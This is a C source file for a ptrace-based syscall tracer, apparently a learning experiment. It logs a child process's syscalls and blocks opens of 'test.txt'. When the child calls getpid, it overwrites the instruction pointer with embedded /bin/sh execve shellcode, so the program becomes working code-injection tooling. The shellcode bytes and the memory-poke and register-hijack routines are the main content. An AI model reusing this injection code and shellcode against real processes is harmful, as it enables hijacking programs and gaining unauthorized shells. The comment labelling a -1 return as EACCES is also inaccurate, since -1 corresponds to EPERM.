#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <arpa/inet.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/reg.h>
#include <sys/user.h>
#include <sys/socket.h>
#include <netinet/in.h>

// --- ANSI Color Codes ---
#define RESET   "\033[0m"
#define RED     "\033[31m"
#define GREEN   "\033[32m"
#define YELLOW  "\033[33m"
#define BLUE    "\033[34m"
#define MAGENTA "\033[35m"
#define CYAN    "\033[36m"
#define BOLD    "\033[1m"

const char* syscall_names[335] = {
    [0] = "read", [1] = "write", [2] = "open", [3] = "close", 
    [4] = "stat", [5] = "fstat", [6] = "lstat", [7] = "poll",
    [8] = "lseek", [9] = "mmap", [10] = "mprotect", [11] = "munmap", 
    [12] = "brk", [13] = "rt_sigaction", [14] = "rt_sigprocmask", [15] = "rt_sigreturn", 
    [16] = "ioctl", [17] = "pread64", [18] = "pwrite64", [19] = "readv", 
    [20] = "writev", [21] = "access", [22] = "pipe", [23] = "select", 
    [24] = "sched_yield", [25] = "mremap", [26] = "msync", [27] = "mincore", 
    [28] = "madvise", [29] = "shmget", [30] = "shmat", [31] = "shmctl", 
    [32] = "dup", [33] = "dup2", [34] = "pause", [35] = "nanosleep", 
    [36] = "getitimer", [37] = "alarm", [38] = "setitimer", [39] = "getpid", 
    [40] = "sendfile", [41] = "socket", [42] = "connect", [43] = "accept", 
    [44] = "sendto", [45] = "recvfrom", [46] = "sendmsg", [47] = "recvmsg", 
    [48] = "shutdown", [49] = "bind", [50] = "listen", [51] = "getsockname", 
    [52] = "getpeername", [53] = "socketpair", [54] = "setsockopt", [55] = "getsockopt", 
    [56] = "clone", [57] = "fork", [58] = "vfork", [59] = "execve", 
    [60] = "exit", [61] = "wait4", [62] = "kill", [63] = "uname", 
    [64] = "semget", [65] = "semop", [66] = "semctl", [67] = "shmdt", 
    [68] = "msgget", [69] = "msgsnd", [70] = "msgrcv", [71] = "msgctl", 
    [72] = "fcntl", [73] = "flock", [74] = "fsync", [75] = "fdatasync", 
    [76] = "truncate", [77] = "ftruncate", [78] = "getdents", [79] = "getcwd", 
    [80] = "chdir", [81] = "fchdir", [82] = "rename", [83] = "mkdir", 
    [84] = "rmdir", [85] = "creat", [86] = "link", [87] = "unlink", 
    [88] = "symlink", [89] = "readlink", [90] = "chmod", [91] = "fchmod", 
    [92] = "chown", [93] = "fchown", [94] = "lchown", [95] = "umask", 
    [96] = "gettimeofday", [97] = "getrlimit", [98] = "getrusage", [99] = "sysinfo", 
    [100] = "times", [101] = "ptrace", [102] = "getuid", [103] = "syslog", 
    [104] = "getgid", [105] = "setuid", [106] = "setgid", [107] = "geteuid", 
    [108] = "getegid", [109] = "setpgid", [110] = "getppid", [111] = "getpgrp", 
    [112] = "setsid", [113] = "setreuid", [114] = "setregid", [115] = "getgroups", 
    [116] = "setgroups", [117] = "setresuid", [118] = "getresuid", [119] = "setresgid", 
    [120] = "getresgid", [121] = "getpgid", [122] = "setfsuid", [123] = "setfsgid", 
    [124] = "getsid", [125] = "capget", [126] = "capset", [127] = "rt_sigpending", 
    [128] = "rt_sigtimedwait", [129] = "rt_sigqueueinfo", [130] = "rt_sigsuspend", [131] = "sigaltstack", 
    [132] = "utime", [133] = "mknod", [134] = "uselib", [135] = "personality", 
    [136] = "ustat", [137] = "statfs", [138] = "fstatfs", [139] = "sysfs", 
    [140] = "getpriority", [141] = "setpriority", [142] = "sched_setparam", [143] = "sched_getparam", 
    [144] = "sched_setscheduler", [145] = "sched_getscheduler", [146] = "sched_get_priority_max", [147] = "sched_get_priority_min", 
    [148] = "sched_rr_get_interval", [149] = "mlock", [150] = "munlock", [151] = "mlockall", 
    [152] = "munlockall", [153] = "vhangup", [154] = "modify_ldt", [155] = "pivot_root", 
    [156] = "_sysctl", [157] = "prctl", [158] = "arch_prctl", [159] = "adjtimex", 
    [160] = "setrlimit", [161] = "chroot", [162] = "sync", [163] = "acct", 
    [164] = "settimeofday", [165] = "mount", [166] = "umount2", [167] = "swapon", 
    [168] = "swapoff", [169] = "reboot", [170] = "sethostname", [171] = "setdomainname", 
    [172] = "iopl", [173] = "ioperm", [174] = "create_module", [175] = "init_module", 
    [176] = "delete_module", [177] = "get_kernel_syms", [178] = "query_module", [179] = "quotactl", 
    [180] = "nfsservctl", [181] = "getpmsg", [182] = "putpmsg", [183] = "afs_syscall", 
    [184] = "tuxcall", [185] = "security", [186] = "gettid", [187] = "readahead", 
    [188] = "setxattr", [189] = "lsetxattr", [190] = "fsetxattr", [191] = "getxattr", 
    [192] = "lgetxattr", [193] = "fgetxattr", [194] = "listxattr", [195] = "llistxattr", 
    [196] = "flistxattr", [197] = "removexattr", [198] = "lremovexattr", [199] = "fremovexattr", 
    [200] = "tkill", [201] = "time", [202] = "futex", [203] = "sched_setaffinity", 
    [204] = "sched_getaffinity", [205] = "set_thread_area", [206] = "io_setup", [207] = "io_destroy", 
    [208] = "io_getevents", [209] = "io_submit", [210] = "io_cancel", [211] = "get_thread_area", 
    [212] = "lookup_dcookie", [213] = "epoll_create", [214] = "epoll_ctl_old", [215] = "epoll_wait_old", 
    [216] = "remap_file_pages", [217] = "getdents64", [218] = "set_tid_address", [219] = "restart_syscall", 
    [220] = "semtimedop", [221] = "fadvise64", [222] = "timer_create", [223] = "timer_settime", 
    [224] = "timer_gettime", [225] = "timer_getoverrun", [226] = "timer_delete", [227] = "clock_settime", 
    [228] = "clock_gettime", [229] = "clock_getres", [230] = "clock_nanosleep", [231] = "exit_group", 
    [232] = "epoll_wait", [233] = "epoll_ctl", [234] = "tgkill", [235] = "utimes", 
    [236] = "vserver", [237] = "mbind", [238] = "set_mempolicy", [239] = "get_mempolicy", 
    [240] = "mq_open", [241] = "mq_unlink", [242] = "mq_timedsend", [243] = "mq_timedreceive", 
    [244] = "mq_notify", [245] = "mq_getsetattr", [246] = "kexec_load", [247] = "waitid", 
    [248] = "add_key", [249] = "request_key", [250] = "keyctl", [251] = "ioprio_set", 
    [252] = "ioprio_get", [253] = "inotify_init", [254] = "inotify_add_watch", [255] = "inotify_rm_watch", 
    [256] = "migrate_pages", [257] = "openat", [258] = "mkdirat", [259] = "mknodat", 
    [260] = "fchownat", [261] = "futimesat", [262] = "newfstatat", [263] = "unlinkat", 
    [264] = "renameat", [265] = "linkat", [266] = "symlinkat", [267] = "readlinkat", 
    [268] = "fchmodat", [269] = "faccessat", [270] = "pselect6", [271] = "ppoll", 
    [272] = "unshare", [273] = "set_robust_list", [274] = "get_robust_list", [275] = "splice", 
    [276] = "tee", [277] = "sync_file_range", [278] = "vmsplice", [279] = "move_pages", 
    [280] = "utimensat", [281] = "epoll_pwait", [282] = "signalfd", [283] = "timerfd_create", 
    [284] = "eventfd", [285] = "fallocate", [286] = "timerfd_settime", [287] = "timerfd_gettime", 
    [288] = "accept4", [289] = "signalfd4", [290] = "eventfd2", [291] = "epoll_create1", 
    [292] = "dup3", [293] = "pipe2", [294] = "inotify_init1", [295] = "preadv", 
    [296] = "pwritev", [297] = "rt_tgsigqueueinfo", [298] = "perf_event_open", [299] = "recvmmsg", 
    [300] = "fanotify_init", [301] = "fanotify_mark", [302] = "prlimit64", [303] = "name_to_handle_at", 
    [304] = "open_by_handle_at", [305] = "clock_adjtime", [306] = "syncfs", [307] = "sendmmsg", 
    [308] = "setns", [309] = "getcpu", [310] = "process_vm_readv", [311] = "process_vm_writev", 
    [312] = "kcmp", [313] = "finit_module", [314] = "sched_setattr", [315] = "sched_getattr", 
    [316] = "renameat2", [317] = "seccomp", [318] = "getrandom", [319] = "memfd_create", 
    [320] = "kexec_file_load", [321] = "bpf", [322] = "execveat", [323] = "userfaultfd", 
    [324] = "membarrier", [325] = "mlock2", [326] = "copy_file_range", [327] = "preadv2", 
    [328] = "pwritev2", [329] = "pkey_mprotect", [330] = "pkey_alloc", [331] = "pkey_free", 
    [332] = "statx", [333] = "io_pgetevents", [334] = "rseq",
};

// --- Shellcode Payload (Spawns /bin/sh) ---
unsigned char shellcode[] = {
    0x48, 0x31, 0xf6,                         // xor rsi, rsi
    0x56,                                     // push rsi
    0x48, 0xbf, 0x2f, 0x62, 0x69, 0x6e,       // mov rdi, 0x68732f2f6e69622f
    0x2f, 0x2f, 0x73, 0x68,                   // ('/bin//sh')
    0x57,                                     // push rdi
    0x54,                                     // push rsp
    0x5f,                                     // pop rdi
    0x6a, 0x3b,                               // push 59 (execve syscall)
    0x58,                                     // pop rax
    0x99,                                     // cdq
    0x0f, 0x05                                // syscall
};

// --- Helpers ---

void read_string_from_target(pid_t child_pid, unsigned long address, char* buffer, size_t size) {
    size_t bytes_read = 0;
    while (bytes_read < size - 1) {
        unsigned long aligned_addr = (address + bytes_read) - ((address + bytes_read) % sizeof(long));
        errno = 0;
        long data = ptrace(PTRACE_PEEKDATA, child_pid, aligned_addr, NULL);
        if (errno != 0) { buffer[bytes_read] = '\0'; return; }
        char* bytes = (char*)&data;
        for (size_t i = (address + bytes_read) % sizeof(long); i < sizeof(long); ++i) {
            if (bytes[i] == '\0') { buffer[bytes_read] = '\0'; return; }
            if (bytes_read < size - 1) buffer[bytes_read++] = bytes[i];
        }
    }
    buffer[size - 1] = '\0';
}

void write_bytes_to_target(pid_t child_pid, unsigned long address, unsigned char* bytes, size_t len) {
    size_t i = 0;
    while (i < len) {
        unsigned long aligned_addr = (address + i) - ((address + i) % sizeof(long));
        long data = ptrace(PTRACE_PEEKDATA, child_pid, aligned_addr, NULL); // Read original word
        
        char* word_bytes = (char*)&data;
        size_t offset = (address + i) % sizeof(long);
        
        // Modify bytes in the word
        for (size_t j = offset; j < sizeof(long) && i < len; ++j, ++i) {
            word_bytes[j] = bytes[i]; // Careful with 'i' increment here
        }
        
        ptrace(PTRACE_POKEDATA, child_pid, aligned_addr, data); // Write modified word back
    }
}

void read_bytes_from_target(pid_t child_pid, unsigned long address, void* buffer, size_t size) {
    // (Keep the implementation from controller_v5)
    size_t bytes_read = 0;
    unsigned char* buf_ptr = (unsigned char*)buffer;
    while (bytes_read < size) {
        unsigned long aligned_addr = (address + bytes_read) - ((address + bytes_read) % sizeof(long));
        errno = 0;
        long data = ptrace(PTRACE_PEEKDATA, child_pid, aligned_addr, NULL);
        if (errno != 0) return;
        unsigned char* word = (unsigned char*)&data;
        for (size_t i = (address + bytes_read) % sizeof(long); i < sizeof(long) && bytes_read < size; ++i)
            buf_ptr[bytes_read++] = word[i];
    }
}

int main(int argc, char *argv[]) {
    if (argc < 2) { fprintf(stderr, "Usage: %s <program> [args]\n", argv[0]); return 1; }
    
    pid_t child_pid = fork();
    if (child_pid == 0) {
        ptrace(PTRACE_TRACEME, 0, NULL, NULL);
        kill(getpid(), SIGSTOP);
        execv(argv[1], &argv[1]);
        perror("execv failed");
        exit(1);
    }

    waitpid(child_pid, NULL, 0);
    ptrace(PTRACE_SETOPTIONS, child_pid, 0, PTRACE_O_TRACESYSGOOD);
    ptrace(PTRACE_SYSCALL, child_pid, NULL, NULL); waitpid(child_pid, NULL, 0);
    ptrace(PTRACE_SYSCALL, child_pid, NULL, NULL); waitpid(child_pid, NULL, 0);

    printf(BLUE "\n[INFO] Master Controller (Injection Enabled) Started. Attaching to %d...\n" RESET, child_pid);
    printf(YELLOW "[INFO] Trigger for Injection: 'getpid' syscall (39)\n" RESET);

    int hijack_pending = 0;

    while (1) {
        // --- SYSCALL ENTRY ---
        ptrace(PTRACE_SYSCALL, child_pid, NULL, NULL);
        int status;
        waitpid(child_pid, &status, 0);
        if (WIFEXITED(status)) break;

        struct user_regs_struct regs;
        ptrace(PTRACE_GETREGS, child_pid, NULL, &regs);
        unsigned long syscall_num = regs.orig_rax;
        const char* name = (syscall_num < 335 && syscall_names[syscall_num]) ? syscall_names[syscall_num] : "unknown";

        // [INJECTION TRIGGER]
        if (syscall_num == 39) { // getpid
            printf(BOLD RED "\n[!!!] INJECTION TRIGGER DETECTED: getpid() [!!!]" RESET "\n");
            printf(RED "    --> Overwriting instructions at RIP: 0x%llx\n", regs.rip);
            printf(RED "    --> Injecting /bin/sh shellcode...\n");

            // Write shellcode directly at the current Instruction Pointer
            // This destroys the getpid call and replaces it with our code.
            write_bytes_to_target(child_pid, regs.rip, shellcode, sizeof(shellcode));

            printf(RED "    --> Resuming process to execute shellcode...\n" RESET);
            ptrace(PTRACE_CONT, child_pid, NULL, NULL); // Continue execution
            
            // We detach now because the process has morphed into a shell.
            // The user can now interact with the shell directly.
            waitpid(child_pid, &status, 0); 
            break; 
        }

        // [HIJACK DETECTOR - from v5]
        if (syscall_num == 257) { 
            char filename[256];
            read_string_from_target(child_pid, regs.rsi, filename, 256);
            if (strcmp(filename, "test.txt") == 0) {
                printf(BOLD YELLOW "[HIJACK] Target 'test.txt' found. Blocking..." RESET "\n");
                hijack_pending = 1;
            }
        }

        // --- SYSCALL EXIT ---
        ptrace(PTRACE_SYSCALL, child_pid, NULL, NULL);
        waitpid(child_pid, &status, 0);
        if (WIFEXITED(status)) break;

        // [HIJACK EXECUTOR - from v5]
        if (hijack_pending) {
            ptrace(PTRACE_GETREGS, child_pid, NULL, &regs);
            regs.rax = -1; 
            ptrace(PTRACE_SETREGS, child_pid, NULL, &regs);
            hijack_pending = 0;
            printf(YELLOW "    --> Blocked with EACCES (-1)\n" RESET);
        }

        // Simple Log
        if (syscall_num != 39)
            printf(CYAN "SYSCALL: %s (%ld)\n" RESET, name, syscall_num);
    }

    printf(BLUE "[INFO] Controller exiting.\n" RESET);
    return 0;
}